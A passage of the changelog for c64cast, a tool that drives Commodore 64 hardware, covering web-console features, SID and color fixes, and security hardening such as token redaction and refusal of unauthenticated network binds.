  than its own `Host` (the handshake is closed before `accept`), and the POST
  requires an `application/json` content type. A request with **no** `Origin` is
  still served: that is `curl`, `wscat` or a script, which is exactly the caller
  the open mode describes.

- **The scene snapshot no longer publishes a WLED sink's trusted addresses or a
  MIDI port's name.** `SCENE_CONFIG_JSON`, written to be pasted into a public
  video description, listed a `wled` scene's `sink_allow` addresses (the only
  barrier against frame injection, and so exactly the source address a LAN
  peer would need to forge) and a `midi` or `asid` scene's port name, which
  often carries a device's or its owner's name. All three are now left out,
  as the connection target already was.

- **The scene snapshot names a slideshow's or launcher's files, not their full
  paths.** `SCENE_CONFIG_JSON`, written to be pasted into a public video
  description, carried a `slideshow` or `launcher` scene's `file` exactly as
  configured, so `/home/<account>/…` published the operator's account name and
  folder layout, and a URL entry kept any `user:password@` it carried. Each
  entry is now its last path component, and a URL is redacted, as video and
  SID scenes already were.

- **`validate_scene_cfg` is reachable from the network, and did unbounded
  filesystem work there.** The load-time SID header check read its whole
  candidate file with no guard, so a config naming a FIFO `x.sid` blocked the
  validate request thread forever and a multi-gigabyte one exhausted memory; it
  now requires a regular file and caps the read. A `**` glob whose first path
  segment is itself a pattern under `/` — a walk of every mounted volume inside
  one HTTP request — is refused outright. A general depth or time bound on glob
  expansion is still open; the ceiling trades against legitimately deep HVSC and
  media trees.

- **A read-only viewer link can no longer lock the operator out of the
  console.** Viewers could open every console socket and every screen stream
  the host allows, after which the operator's own console was refused. Viewers
  may now take every slot but a reserve kept for a full token: 2 of the 8
  console sockets and 1 of the 4 screen streams.

- **A read-only viewer link no longer shows the host's absolute config or media paths.**
  The session status, the config root list, the media listing and the session
  log handed a viewer the full path of the running config, of each config and
  media root, and of each media file, which names the operator's home
  directory. A viewer now sees a config's name under its root and each media
  file's path under its root. The log and a failed start's error show the same
  names, and any other path under the home directory starts with `~`.

- `[web].viewer_token` set to the same value as `[web].token` is now refused
  when the credentials are resolved, rather than at app construction:
  `auth.match_role` compares the full token first, so one secret pasted into
  both fields — or both fed from a single secret-manager entry — silently
  granted every holder of the "read-only" link start, stop, config writes
  and media upload. The refusal names the reason and exits `2` instead of
  raising a `ValueError` out of the middle of a FastAPI app build.

- **`[wled].listen` bound a tokenless control surface to the network by
  default, and only warned about it.** Mode 1 covers everything the control
  plane's four verbs do and more — `on=false` pauses, `seg[].fx` jumps scenes,
  `sx`/`ix` sweep live params, `pal`/`col` force the palette, a preset save
  writes the data dir — while carrying no token at all and being advertised over
  mDNS, so any host on the segment could drive the show. Yet `[control]`, whose
  whole surface is pause/resume/skip/reload, *refuses* to bind off loopback
  without a credential, and this only logged a warning. It now refuses the same
  way, with `[wled].allow_unauthenticated = true` as the opt-in for a network
  you trust — a config flag rather than a token because the WLED protocol has
  none to offer and LAN discovery is the entire feature. **This is a breaking
  change for an existing `listen` config:** Mode 1's default endpoint is
  `0.0.0.0:8080`, so a plain `listen = "enabled"` now needs either the opt-in or
  a loopback bind (`listen = "127.0.0.1:8080"`).

- **`[wled].listen` says what it exposes.** Turning on the virtual WLED device
  binds its JSON/WebSocket API on every interface with no token and advertises
  it over mDNS, and a reachable client can pause the run, jump scenes, sweep
  live params, force the palette and write presets — the same capability
  `validate_control_cfg` refuses to leave unauthenticated off loopback. LAN
  discovery is the point of the feature, so this warns rather than refuses, but
  it no longer happens silently.

## [0.4.0] - 2026-08-30

### Upgrade notes

- **`[color].flicker_tolerance` is new, and its flicker sits inside the ITU-R
  BT.1702 photosensitive-seizure band.** It is opt-in and off by default.
  `[color].flicker_max_luma_delta` (default 0.075) bounds the brightness gap
  that governs the hazard, but it warns rather than refuses — read
  [caveats.md](docs/caveats.md) before turning this on.

- **A `[control]` plane bound to a non-loopback address now needs a token.**
  With `[control].host` set to anything other than `127.0.0.1`, `localhost` or
  `::1` and `[control].token` empty, the run used to start with a warning; it is
  now a configuration error, refused before the hardware is opened and reported
  by `c64cast --doctor`. Set `C64CAST_CONTROL_TOKEN` (preferred) or
  `[control].token`, or open the port deliberately with `[control]
  allow_unauthenticated = true`. Loopback is unchanged. `--serve` is unaffected
  — that surface has never had an open mode.

- **The browser console needs the new `web` extra.** A `c64cast[all]` install
  picks it up on a plain `uv tool upgrade c64cast`; a narrower install does not,
  because extras do not accumulate — name every extra you want in one command:

  ```bash
  uv tool install --force 'c64cast[video,midi,web]'
  ```

  Without it, `--serve` reports the missing extra instead of starting. `c64cast
  --doctor` lists what the running install can import.

- **If your config's first line is a version-pinned `#:schema` URL, replace
  it.** `c64cast --doctor` now reports a directive that has stopped describing
  this install and prints the replacement; `c64cast --print-schema-path` gives
  it on its own. Put its answer on line 1 with `#:schema ` in front — it names
  the schema inside your install, so every future upgrade updates it too and
  this is the last time you touch the line.

### Added

- **`c64cast --serve` runs a web console host** (with the new `web` extra). The
  program becomes a server that owns the Commodore and starts, stops and
  switches shows on request, re-reading the config from disk on every start.
  New `[web]` section: `enabled`, `host`, `port`, `autostart`, `settle_s`.
  Lifecycle routes are `GET /api/session` and
  `POST /api/session/{start,stop,switch,reload}`; `GET /api/introspect` returns
  the whole config model as JSON; `WS /api/ws` carries live state and log lines
  as they happen. A start answers `202` and reports over the socket; a start
  while something runs is a `409`; a config that will not run is a `422` refused
  before anything touches the machine. Everything `[control]` already served
  rides the same port and answers `503` between shows.

- **The `--serve` host is never unauthenticated.** With no token configured it
  generates one, stores it `0600` under the data directory, and prints a
  ready-to-open login URL. `[web].token` / `token_file` / `$C64CAST_WEB_TOKEN`
  set your own; `[web].viewer_token` grants a read-only role. A browser arriving
  without the cookie gets a token-paste form; scripted callers keep their
  plain-text `401`.

- **The browser console ships prebuilt inside the package** — `uv sync` and
  `pip install` both give a working console with no Node. Node is needed only to
  change it: the sources are Svelte 5 + Vite + TypeScript + Tailwind under
  `web/`, `make web` rebuilds them, and CI fails if the committed bundle and its
  sources disagree. A checkout that has never run `make web` falls back to the
  zero-dependency `/perf` page with a line in the log saying so.

- **The console browses a config library, not a raw file list.** The Session tab
  shows Favorites and Recently launched; the full searchable, sortable list —
  with a show/hide toggle for the packaged examples — lives on the Editor tab.
  Favorites and recents are server-side state
  (`~/.local/share/c64cast/console.json`), shared across devices, and a launch
  from any surface counts as a recent. Files show a short name (the config root
  and `.toml` stripped, subdirectories kept); double-clicking one starts it; a
  persistent Start/Switch button tracks the selection on every tab; starting a
  show switches to the Live tab once it comes up. There is no more "host
  default" config — the supervisor reports `config_ref` before the first start.

- **The console reads and edits configs.** `[web].config_roots` bounds which
  directories it may read and write `.toml` files in — nothing outside a root
  (including through a symlink planted inside one), nothing that is not `.toml`.
  The *Settings* view gives every scene field and setting a typed control with
  the same one-line explanation `--describe` prints, a `live` mark on the ones a
  reload picks up, and the value the loader actually resolved; a finder searches
  all 167 settings past the "only what this file changes" filter. Edited rows
  are marked and counted; **Save** writes them in one request, **Undo** and
  **Discard** drop them, and **Clear** stops the file setting a field and shows
  what applies instead. The browser never writes TOML — `PATCH
  /api/configs/{ref}` takes named field edits and the host composes the file
  through the loader's own dataclasses, so two consoles editing different
  sections do not clobber each other. A save that would not load is refused with
  the loader's own reason, the file untouched, the prior text kept as a hidden
  `.bak` sibling. The *Source* editor is still how you write a config you have
  annotated by hand, and the only way to edit an ensemble master.

- **Structural edits from the console.** Each scene has **Duplicate** and
  **Remove**; **Add scene** has a type picker; **↑**/**↓** reorder it
  (`PATCH /api/configs/{ref}/scenes/{index}`). New / Duplicate / Delete on the
  Editor work on a packaged example too — the intended way to fork one into an
  editable starting point. These write immediately, so staged edits have to be
  saved or discarded first; removing the last scene is refused; a new scene with
  no media saves with a report of what is still missing rather than being
  refused. A config carrying a DMA password is refused outright.

- **A media picker and browser upload.** `GET /api/media?kind=&q=` browses
  `[web].media_read_write` — a *kind → directory* table, replacing the
  unreleased `media_roots` — and `media_read_only`, defaulting to the four
  directories the loader already defaults to. A `file =` field is a combobox
  (free text, a glob, a comma-separated list and a directory all stay typeable)
  and is its own search box, debouncing into a live query with a "truncated"
  note past the cap. **Upload…** or a drag-drop streams the file straight to
  disk (`PUT /api/media/{name}`, never buffered whole in memory), PATCHes the
  field, and never overwrites — a taken name becomes `clip-2.mp4`. A real
  progress bar with a Cancel button; a `viewer` token is refused; an unknown
  `media_read_write` kind fails at startup.

- **A Live performance screen** — the beat grid, the clip grid, the effect rack
  and the look pads on one page. The tempo with a pulse on the current beat and
  **Tap**; a pad per `[[performance.clips]]` entry lit for what is playing and
  what is queued, with the count-in in beats; a bypass button and a slider for
  every knob the current scene's effects declare; eight pads that recall or
  store a look. It drives the same engine a MIDI controller drives, off the same
  live feed the rest of the console reads. Pads are pressed and released, so a
  `gate` clip holds while your finger is down. An ensemble puts each machine on
  its own tab and address (`/live/left`). A read-only token watches all of it
  and drives none of it.

- **A Tune panel on the Live screen** — the color pipeline, the generator and
  the scope from a phone: dither strength and method, palette mode, color
  matching, cell strategy, motion smoothing, auto-fit, every generator's speed
  and scale, the scope's gain. It is generated from what the running scene
  declares, so no control on it does nothing, and a knob turned in the browser
  is recorded exactly like a MIDI CC.

- **Keep what you tuned, from the browser.** The Tune panel shows every
  color-pipeline change since the show started — where it began and where it is
  now — and writes it into the running config on one tap. The write is a patch
  of the file *on disk*, not a dump of the loaded configuration, and is refused
  if it would leave the config unable to load. A change no field carries is
  listed and marked *runtime only* rather than dropped; a quick-playback run
  gets the same pasteable block the command line prints. `palette_mode` and
  `cell_pick` save back now too — `palette_mode` into whichever `[[scenes]]`
  block was on screen when you turned it, kept separately per scene, and *runtime
  only* for a scene the config never named.

- **Per-scene `[color]` overrides.** Any `[[scenes]]` block can override part of
  the global `[color]` section for itself alone in a `[scenes.color]`
  sub-table; a field left out follows the show-wide default. This is what lets
  one playlist mix a grayscale-forced `mhires` video with a full-color one. A
  live-tuned color knob saves into the scene's own block when that scene
  overrides the field, and into `[color]` otherwise.

- **Transport in the console.** Pause / resume, skip and jump-to-scene (a jump
  is a cut — no interstitial in front of it). The Live tab's **Freeze** freezes
  a video in place with the audio muted, distinct from the machine-level pause
  the C= key does, and appears only for a scene that has a transport; alongside
  it, a scrub bar, press-and-hold rewind / fast-forward, and A/B loop set/clear
  plus recall pads for a video's saved loop points. The old pause/skip moved to
  the legacy `/perf` page.

- **The `/perf` page reaches everything the host will take** — Tune, the tune
  record with a **Keep**, Scenes with a jump, and pause / skip beside the tap
  tempo, alongside the clips, effect rack, tempo and looks it already had. It
  stays the zero-dependency gig-day fallback.

- **The Live screen can be driven from the keyboard** — Space pauses, `t` taps
  the tempo, `n` skips, `f` freezes, `l` toggles the A/B loop, `[`/`]` rewind
  and fast-forward while held, `1`–`8` launch a clip slot, `?` shows or hides
  the scene list. Every shortcut backs off the moment a text field, select or
  button has the focus, and none reaches past a read-only console.

- **Hand somebody a read-only link.** The Session screen mints a viewer link on
  the first ask — not at startup — and then keeps it, so it still opens after a
  restart. It follows the show and can do nothing else: no start, no stop, no
  tuning, no config writes. Setting `[web].viewer_token` yourself still works
  and is used as-is.

- **The C64's screen, in the browser.** The Live screen shows the picture, and
  it comes from the machine rather than from c64cast: the Ultimate 64's FPGA
  taps the VIC's own output and sends it as UDP, taking no C64 cycles — so it is
  what the VIC actually painted, right even for a game under the launcher or a
  machine somebody is typing on. Press **Watch** to start it and **Stop** to end
  it; leaving the screen ends it too. `[web].screen_fps` sets how often the host
  encodes a frame, and `0` turns the picture off. Ultimate 64 only, and the
  console says so on a U2+ or TeensyROM+ rather than showing a blank panel.
  `/perf` gets the picture too, as one scriptless `<img>`.

- **A color field is the sixteen colors.** `border` and `background` accept a
  C64 color name or an index, with a selector saying which you are writing, and
  a color field draws the palette as swatches from the host's own emitted
  colors. `force_palette_colors` gains the same treatment — a count, or a
  whitelist picked from the swatches.

- **The log follows you** — a collapsed bar on every screen showing the latest
  line, opening in place, so a refused save or a scene that failed mid-show is
  not a tab away from wherever you were.

- **The console says what a reload will apply.** A reload re-reads the file and
  rebuilds the scenes, but `[audio]`, `[video]` and `[ultimate64]` are read once
  when the session starts. The save now says which of your changes a reload
  covers and which need a restart, the staged-edit bar warns before you save
  rather than after, and the running-show banner offers a **Restart on this
  config** when a reload would not be enough. The Configs screen flags the
  running show and offers **Reload scenes** there.

- **`[web].setup_wizard` — a one-time, unauthenticated first-run form for a
  pre-provisioned appliance.** Off by default, and meant only for an OS image
  that ships c64cast with no connection target and no token anyone has seen:
  while pending, the console shell and `/api/setup` are reachable with no
  credential and every other route answers `503`. Completing it writes machine
  settings the same way `--save-settings` does, restarts the host in place, and
  signs the browser in to the ordinary token-gated console. `c64cast
  --reset-setup` clears the marker so the next `--serve` asks again. See
  [SECURITY.md](SECURITY.md) for the exposure this opens and when it closes.

- **The web console advertises itself over mDNS** (`_c64cast._tcp.local.`) when
  `--serve` binds a non-loopback `host`, so a discovery client can tell an
  unconfigured box from a configured one without first knowing its IP. The TXT
  record carries the c64cast version and whether the setup window is still open.
  Needs the `web` extra's new `zeroconf` dependency; silent on the loopback
  default.

- **A session supervisor (`c64cast/app/serve.py`).** `SessionManager` moves one
  session through `idle → starting → running → stopping → idle`, with a settle
  window between teardown and the next start (the U64's DMA service refuses new
  connections for a few seconds after one closes, and a camera refuses to reopen
  straight after release), a poller that notices a non-looping show ending by
  itself, a bounded log tail, and a run marker that resets the machine on the
  next start if the last run died mid-show.

- **The `[control]` plane can be locked with a shared token.**
  `[control].token` (or `$C64CAST_CONTROL_TOKEN`, which wins) is then required
  on every route including `/perf` and its WebSocket — `Authorization: Bearer`,
  `X-C64Cast-Token` or `?token=` for scripts, `/api/login?token=…` then an
  `HttpOnly; SameSite=Strict` cookie for a browser. `[control].viewer_token`
  grants reads only. The default is empty — today's behavior — and binding a
  non-loopback `host` without a token now warns the run is drivable by anyone
  who can reach it.

- **`--upgrade` and `--check-for-updates` — one command, any install method.**
  `--upgrade` detects whether this install is `uv tool`, pipx, plain pip or a
  development checkout and runs that installer's own upgrade command, keeping the
  extras already installed. It prints the exact command first and asks before
  running it (`--yes` skips the prompt); a development checkout refuses on
  uncommitted changes rather than `git pull` over them. `--check-for-updates`
  asks the same question without touching anything, and `--doctor` folds the
  check into its ENVIRONMENT section (skipped under `--skip-probe`).

- **`c64cast --check-for-updates --write-state` records the answer**, and two
  read-only surfaces report it without querying PyPI themselves: the web
  console's dismissible update banner (`GET /api/update`), and, on the appliance
  image, a login line via the new config-free `c64cast --motd-line`. After 30
  days with no answer at all, both say *that* instead of quoting one that old.
  Nothing is ever installed automatically.

- **`[ultimate64].system` defaults to `"auto"`** and is read from the Ultimate's
  live System Mode at startup. It feeds the CPU clock, the frame rate, the DAC
  NMI latches and the SID PLAY rate; a hand-set value that disagrees with the
  machine now logs a warning and is an error-level `--doctor` finding. Falls
  back to NTSC under `--skip-probe` or on a backend without the setting.

- **`[ultimate64].sid_play_rate`** (default `"auto"`) sets the CIA #1 Timer A
  latch to a vsync tune's own frame rate — see the PAL-tempo fix below. `"off"`
  restores the previous behavior, and a number in Hz pins every vsync tune to
  one rate. CIA-timed (multispeed) tunes self-time and are never overridden.

- **`[ultimate64].sid_video_mode`** (default `"off"`) switches the U64's System
  Mode so its PAL/NTSC timing matches `[ultimate64].system`, correcting SID
  *pitch* — about two thirds of a semitone. Opt-in because it retimes the HDMI
  output (576p50 rather than 480p60); applied live and volatile, followed by a
  C64 reset, and restored at teardown. Ultimate 64 only.

- **`[ultimate64].hdmi_scan_resolution`** (default `"auto"`) drives the U64's
  HDMI upscaler. `"auto"` raises SD to HD only when `sid_video_mode` retimed the
  machine; `"keep"` never touches it; a scan-mode label pins it for the run.
  Newer U64 boards only.

- **`[hardware].host_sid_model`** (`auto` | `6581` | `8580` | `unknown`) —
  declare the SID chip model in the C64 being driven, for links that cannot read
  the SID hardware state. `auto` assumes 6581 on NTSC / 8580 on PAL and warns
  once per run; `unknown` opts out; ignored where the live SID state is readable
  (Ultimate 64).

- **`[hardware].host_sid_chips`** describes a machine with an internal dual-SID
  mod (`{ d400 = "6581", d420 = "8580" }`), so each declared chip gets its own
  verdict against a tune on links that cannot read the SID hardware. Supersedes
  `host_sid_model`.

- **`[hardware].host_sid_tune_match`** (default `"off"`) picks tunes your C64's
  own SID chips can play when a `waveform` scene points at a directory or glob:
  `"prefer"` tries the fits first, `"require"` drops the misfits, and both fall
  back to the whole pool with a warning when nothing fits. Needs `host_sid_chips`
  or an explicit `host_sid_model`.

- **The Ultimate II+'s emulated stereo SIDs are routed, panned and leveled like
  the U64 mixer.** A spare *enabled* side is retargeted to any uncovered chip
  address, `sid_panning` / `sid_volume` are applied to `Pan/Vol EmuSid1/2`, and
  your config comes back at teardown (a side that was disabled is never
  touched). `sid_model` now matches chip models here too, rather than only
  reporting them, moving `Filter Curve` and `Combined Waveforms` together.

- **One log line saying what you will actually hear.** After routing, model
  matching, panning and volume have settled, c64cast reads the hardware back and
  reports the source, model, level and pan answering each of the tune's chip
  addresses, plus anything else still audible. A chip that ends up unmapped,
  muted or on a model the tune did not ask for makes the line a warning.

- **The connect-time log identifies the device** — model, serial and firmware
  (`Ultimate II+ 5D327C (firmware 3.14d, FPGA 122)`, or a TeensyROM+'s USB
  serial number) — because an IP or serial path names an endpoint, not a
  machine, and `192.168.2.64` is the factory default any number of Ultimates
  answer to.

- **New audio warnings**, each once per run: a multi-SID tune on a link that
  cannot route chips (naming the address and both readings of it); a tune
  loading into the RAM under `$D400-$D7FF` on an Ultimate II+; an undeclared
  host SID model; and, when the two audio outputs disagree, which one to listen
  to. Extra SID chips are now also silenced at scene teardown, not just `$D400`.

- **`--doctor` reports unknown config keys as findings** — a warn-level row
  under a new `CONFIG` heading, named by file, table and key, and counted in the
  summary, instead of a stray warning printed above the report. **"Did you
  mean"** now also searches every other section, so a key that is spelled right
  but lives elsewhere (`palette_mode` under `[color]`) is told where it belongs.

- **A video scene's "UP NEXT" name prefers the file's own `title` tag** over its
  filename — a cheap header-only probe, so it costs nothing on files without
  one. URLs already had a real title from yt-dlp.

- **A recorded video's `copyright` line is real when the source offers one** —
  yt-dlp's site-declared `license` and `uploader`, or a local file's
  `copyright` / `rights` container tag. Falls back to `unknown` exactly as
  before when the source has nothing.

- **Video scenes draw a buffering bar on the C64 while they load** — a
  diagonal-striped bar along screen row 22 through the blocking setup work, in
  every display mode; the first video frame wipes it.
  `[video].setup_progress_bar = false` turns it off.

- **`--calibrate-dac` says so on the C64 itself** — a centered title and a
  computed duration line, painted before the first capture; the screen is never
  touched again, so mid-run DMA cannot drop NMI samples and skew the
  measurement.

- **`scripts/diags/video_render_probe.py` now times the host as well as the
  link** — decode / render / total milliseconds per frame, which side binds the
  source frame rate, a `--threads N` pin so two machines compare by single-core
  speed, and `decode_ms` / `render_ms` in the per-frame CSV. Compose cost tracks
  the *source resolution*, not the display mode, so pre-scaling the media is
  usually the fix.

- **`[color].flicker_tolerance` — colors the C64 cannot draw, by alternating two
  of the ones it can.** The bitmap modes hold two screen pages over one shared
  bitmap and flip between them every video field, so the eye fuses each cell's
  pair into an intermediate shade — the trick Dragon Breed and Mayhem in
  Monsterland used. A C64-side raster IRQ drives the alternation at the VIC field
  rate no matter how fast the host is pushing, so it needs no unusual link
  speed, no REU and no sampler — just one extra ~1000-byte page per frame. What
  it fixes is **gradient banding**: a chromatic gradient improves 27-34% in the
  hires modes and a photograph ~1%, but in `mhires`, where four colors share a
  4-pixel-wide cell, a photograph improves 4-32%. Needs `palette_mode =
  "percell"`; the global-4 modes have no per-cell decision for a pair to win,
  and arming says so. `flicker_tolerance` is a cut across a table of pairs
  scored by eye, blind — `"off"` (default), `"clean"`, `"subtle"`, `"visible"` —
  and which pairs qualify follows `[hardware].host_palette`, because what fuses
  is the light a particular machine emits. `[color].flicker_max_luma_delta`
  (default 0.075) bounds the brightness gap that governs the seizure hazard and
  warns rather than refuses. The fused result does not survive a 30 fps capture,
  but c64cast's own preview and `[recording]` reconstruct it correctly.
  `scripts/diags/flicker_score_grid.py` and `[color].flicker_score_pairs` are
  how the table grows. **Off by default, deliberately — see Upgrade notes.**

### Changed

- **c64cast is Beta, not Alpha.** The PyPI trove classifier moves from
  `Development Status :: 3 - Alpha` to `4 - Beta` — four tagged releases in, with
  a settled CLI, config schema and data-directory layout. Nothing about running
  it changes; the `0.x` line still carries no API-stability promise.

- **British spellings are gone from the prose, the code and the console.**
  American English is now the rule for prose, code, comments, identifiers and
  commit messages alike, written down in CLAUDE.md and CONTRIBUTING.md so it
  stops drifting. `grey`/`gray` and `canceled`/`cancelled` are interchangeable
  and both stay; the `grey` color alias still resolves, as it always has.

- **`--version` reports the install directory** after the number. `__version__`
  reads the *installed* distribution's metadata, so unpacking a release archive
  into a working directory moves nothing and the old number keeps being correct
  — a true statement about a different install than the reader changed. The path
  names the environment and the tool that owns it: `uv/tools/`, `pipx/venvs/`,
  or a checkout.

- **Hires picks each cell's color by fitting the whole cell**, not by sampling
  one pixel of it. A hires cell gets two colors and one is the global
  background, so the remaining choice decides most of the frame — fitting the
  cell cuts reconstruction error about a quarter on photographic content
  (−24% mean Lab, holding across every `dither` setting), and it is *stabler*
  than a one-pixel read, which follows sensor noise directly: a static subject
  under noise now stops rewriting the screen. Costs ≈0.8 ms/frame.
  `[color].hires_cell_pick = "sample"` restores the old behavior.

- **A bad scene is refused before the machine is opened.** Config validation now
  checks each `[[scenes]]` block — an unknown `type`, a `generative` `source`
  that does not exist, a `duration_s` on a video scene — including
  `follower_only` scenes, with the same exit code (3) and message plus the name
  of the scene that failed. The web console's **Check** and **Save** get this
  for free.

- **The session lifecycle moved out of `cli.py` into
  `c64cast/app/session.py`** — five composable steps (`validate_configs`,
  `build_session`, `start_services`, `run_foreground`, `teardown_session`) over
  a `Session` object, so a longer-lived host can start, stop and restart a
  session. `cli` re-exports every moved name (`build_stack`, `teardown_stack`,
  `_run_playlists`, `StackBuildError`, …), so anything importing them keeps
  working, and config validation is now hardware-free and separable from the
  build.

- **The `#:schema` line no longer needs maintaining.** `c64cast
  --print-schema-path` prints the value for a config's first line — the schema
  inside the running install — and since an upgrade rewrites that file in place,
  the line stays true release after release. `c64cast --doctor` reports a
  directive that has gone stale (pinned to another version, a path that no
  longer resolves, or a copy of the schema whose contents differ), judged by
  content rather than location, and never rewrites the file. The User's Guide
  now tells you to ask for the path rather than type a version-pinned URL.

- **The User's Guide has an
  [Upgrading](https://github.com/kfox/c64cast/blob/main/docs/guide/04-setting-up.md#upgrading)
  section** — extras do not accumulate, there is a way to check that an upgrade
  worked, and the one mistake the three-line version invites (unpacking a
  release archive over a working directory) is answered in both troubleshooting
  appendices. A release's own notes now lead with how to install or upgrade,
  with the wheel and tarball labeled for the installers that fetch them.

### Fixed

- **PAL SID tunes no longer play ~20% fast.** The C64-side player chained PLAY
  onto the KERNAL's CIA #1 Timer A interrupt, which the KERNAL runs at ≈60 Hz on
  *both* standards — so a tune composed for PAL's 50.12 Hz ran at 60.0 (**+19.7%
  tempo**), across roughly 80% of a full HVSC. `[ultimate64].sid_play_rate` sets
  the latch to the tune's own frame rate; the oscilloscope's host emulator now
  ticks at the real PLAY rate too, which also fixes a latent scope/audio desync
  under `system = "PAL"`.

- **The KERNAL CIA #1 restore latch was the wrong standard's.** The ASID ring
  player and the REU audio pump both wrote `$4025` (PAL's) back at teardown, so
  the jiffy clock ran ~3.8% fast on NTSC after either one until the next reset.
  Both now go through `c64.kernal_cia1_latch(system)`.

- **Colors are matched against the palette your machine actually emits.**
  c64cast measured everything against the VIC-II rendering regardless — an
  Ultimate 64's output is about 25 counts per channel away, 60 on Orange — so on
  a U64 the quantizer sent **18.8% of pixels** to the wrong color, worst on the
  grays, browns and orange. New `[hardware].host_palette` defaults to `"auto"`,
  which asks the machine (an Ultimate 64 reports its own palette; anything else
  is driving a real VIC-II). Set `"u64"`, `"pepto"`, or the path of a VICE
  `.vpl` file to state it outright.

- **Double-buffered bitmap video no longer tears when the link is busy.** A host
  DMA write halts the C64 CPU for about a microsecond per byte, so an 8 KB
  bitmap push stalls it through ~128 raster lines and a bank-swap IRQ meant for
  vblank could run deep in the visible picture — 1.2% of frames split, seam
  about a third of the way down. The handler now checks where the raster is and,
  if it has been pushed past the safe window, stages the frame and commits on a
  later field. Frame rate unchanged; re-measured at zero splits over 1796
  frames (0.28% with flicker blending).

- **The preview window and recording follow a double-buffered scene to the bank
  it actually swapped to.** `render()` read a fixed `$2000`/`$0400` while the
  real swap — driven by a C64-side raster IRQ the host never issues — lands on
  the other bank, so the mirror was a frame stale (ghosting under motion) and
  showed a wrong-bank fusion under `flicker_tolerance`, the one place
  `caveats.md` says to judge from the recording. It now follows the frame
  tracker's own pending-bank byte.

- **The console's token no longer travels further than the terminal.** The login
  URL carries the token, and both `--log-file` and the console's log buffer
  (served over the state feed to every client, a read-only viewer included)
  carried it too. Both now redact to `token=REDACTED`, keyed on the `token=`
  suffix so `viewer_token` and anything added later are covered; the rest of the
  line survives. Treat any token in an older log or bug report as public and
  restart the host to mint a fresh one.

- **A saved configuration no longer absorbs your machine's settings.** Every
  save-back measured "is this worth writing?" against the shipped defaults
  instead of the machine-settings layer, so saving a show config on the machine
  with the capture card wrote that machine's `[video] device` into the file —
  which then overrode the *next* machine. The web console form, the `--init`
  wizard and the on-C64 menu now measure against the machine layer. In the
  console, a machine-supplied value shows as unchanged and **Clear** puts the
  machine's value back rather than the shipped default; a DMA password living in
  machine settings no longer blocks editing an unrelated config.

- **A validation error names the file it came from.** A config is checked with
  your machine settings underneath it, so one stray value in
  `~/.config/c64cast/settings.toml` refused *every* config with an error naming
  only a section. Both editors now name the setting, its value and the source
  file — and only when all three are true: the machine supplies it, the edited
  file is silent about it, and the failure mentions it by name.

- **The console's config list stops showing the packaged examples** with the
  Examples box unchecked, and a checkout's stray `.toml` with them —
  `pyproject.toml`, `mise.toml`, each book's `book.toml`, and the `scripts/` and
  `docs/` trees. A directory named in `config_roots` is still listed in full.

- **One name for a configuration, everywhere the console shows one** — every
  surface now renders the short form, the config root label and the `.toml`
  suffix dropped, any subdirectory kept.

- **Check and Save flag a scene that names media that is not there** — a warning
  rather than a refusal, since a file may arrive before showtime or belong to
  another machine in an ensemble. URLs and globs are left alone.

- **Unsaved config edits survive leaving the screen** — edits belong to the
  console now, not the screen, and the Configs tab carries a dot while any are
  outstanding.

- **The console's finder falls back to descriptions** when a query matches no
  setting name — `cell_strategy` is not a word anybody guesses.

- **The console no longer scrolls sideways on a phone** — one long log line or
  one absolute path used to make the whole page wider than the viewport.

- **A refused start says why, everywhere it can be tried.**
  `session.SessionConfigError` now carries the same diagnostic `validate_configs`
  logs, so the `422` names the actual scene or setting; the shell's tab-bar
  Start button hands the refusal to the Session screen instead of swallowing it
  into the browser console.

- **The web console pre-flights a config before claiming a start or switch.**
  `launch()` — the one function every launch surface goes through — checks the
  config first and refuses locally if it would not run.
  `POST /api/configs/{ref}/validate` now returns a `diagnostics` list
  (`doctor.validate_load_result`), so a bad config names everything wrong at
  once instead of one problem per click, and validates the file as it stands on
  disk when called with no body.

- **Deleting a config no longer says "stop it" after you already have** — the
  route now checks whether the supervisor is actually mid-show with that config,
  not just whether it is the last one named.

- **`[ultimate64].url` takes the address you already know how to write** —
  `u64://HOST`, or the bare `192.168.2.64` the shipped example promises, as the
  `http://HOST` both of them mean. A `?query` knob or a `tr://` target in that
  field is refused rather than applied.

- **The hires cell picker can be saved.** `cell_pick` is offered as a live knob
  by every control surface but was never connected to `[color]
  hires_cell_pick`; every save-back skipped it. It is now written like the rest
  of the color pipeline, and a test holds the mapping to the display modes' own
  registries so the next live knob cannot ship half-connected.

- **A recorded scene's description no longer hands you a `TODO`** — every video
  scene's `SCENE_CONFIG_JSON` carried `copyright: TODO: add source link /
  license / attribution`, printed straight into the block you paste under a
  video. It now reads `unknown`, and says why.

- **Video scenes on the Ultimate Audio sampler path no longer stall ~2 seconds
  at startup** — `VideoScene` started the sampler's blocking prebuffer before
  the demuxer that feeds it. The demuxer starts first now.

- **`--calibrate-dac` no longer logs 404 tracebacks while isolating the mixer**
  — it now touches only the mixer items the machine's own snapshot reported, and
  a write that still fails aborts the run rather than silently measuring a
  half-isolated mixer.

- **An Ultimate II+ says up front that it has no SID config surface** instead of
  reading the firmware's empty-success answer for a missing category as real
  state and planning against it. The device's category list is probed once,
  after reachability is proven; SID tunes then play on whatever answers their
  addresses, with the model verdict from `[hardware].host_sid_model`.

- **The Ultimate II+'s Ultimate Audio sampler is detected again** — the probe
  now reads the sampler volumes from `Audio Output Settings` as well as the
  U64's `Audio Mixer` category, so a mapped and audible sampler is no longer
  silently downgraded to the 4-bit `$D418` DAC.

- **A tune routed onto an UltiSID core to match its chip model is now audible**
  — the fallback now disables `Auto Address Mirroring` and the physical socket
  it displaces, both already covered by the snapshot/restore.

- **SIGINT/SIGTERM always end the process.** A stuck teardown thread used to
  leave a run that would not exit and would not log why. The installed entry
  point now force-exits once nothing can stall it (flushing output and
  `--log-file` first), a second signal restores the default disposition for
  whichever signal actually arrived, and a paused scene's resume waits on the
  stop event rather than a bare `sleep(1)`. `--serve`'s host gained the same
  three-strike escape hatch the one-shot CLI already had.

## [0.3.0] - 2026-08-09

### Added

- **A TeensyROM+ inside an Ultimate needs `Bus Operation Mode = Writes`, and the
  documentation now says so.** On the firmware's `Quiet` default the pairing may
  play with a constant hiss under the audio, which reads as a c64cast audio
  problem and is not one — the fix is F2 → Cartridge and ROM Settings on the
  Ultimate, and no `[audio]` or `[dsp]` knob substitutes for it. c64cast can't
  provision this the way it does the REU and the sampler, because on that rig the
  connection is `tr://` to the TeensyROM+ and there is no link to the Ultimate
  whose setting it is. Documented in the User's Guide setup chapter, the
  reference guide's DAC section, `caveats.md` and `troubleshooting.md`.

- **`--calibrate-dac` now says which *kind* of unsteady a refused ring was.** A
